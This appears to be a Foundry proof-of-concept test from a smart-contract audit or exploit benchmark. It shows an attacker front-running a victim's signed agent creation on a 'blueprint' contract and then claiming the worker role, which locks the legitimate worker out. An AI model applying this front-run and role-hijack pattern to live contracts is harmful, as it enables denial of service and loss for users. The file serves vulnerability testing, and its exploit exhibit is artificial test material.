// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L04_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal signer;
    bytes32 internal pid;
    bytes32 internal reqId;

    string internal constant PROPOSAL = "base64Proposal";
    string internal constant SERVER = "server";

    function _setupNftAndSigner() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        signer = vm.addr(0xA11CE);
        nft.mint(signer, 1);
    }

    function _createViaSig() private returns (bytes32) {
        pid = keccak256("sig-grief-project");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address attacker = address(0xB0B);
        vm.prank(attacker);
        return blueprint.createAgentWithSigWithNFT(pid, PROPOSAL, address(0), SERVER, sig, 1);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupNftAndSigner();
        reqId = _createViaSig();

        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid, reqId
        );

        vm.prank(workerAddress);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data);
        assertTrue(okBefore, "legit worker could not claim before attack");

        address attacker = address(0xB0B);
        vm.prank(attacker);
        bool ok = _bypass("attackerClaimsWorker", address(blueprint), data);
        assertTrue(ok, "attacker could not claim worker role");

        vm.prank(workerAddress);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data);
        assertFalse(okAfter, "legit worker still can claim after attack");
    }
}
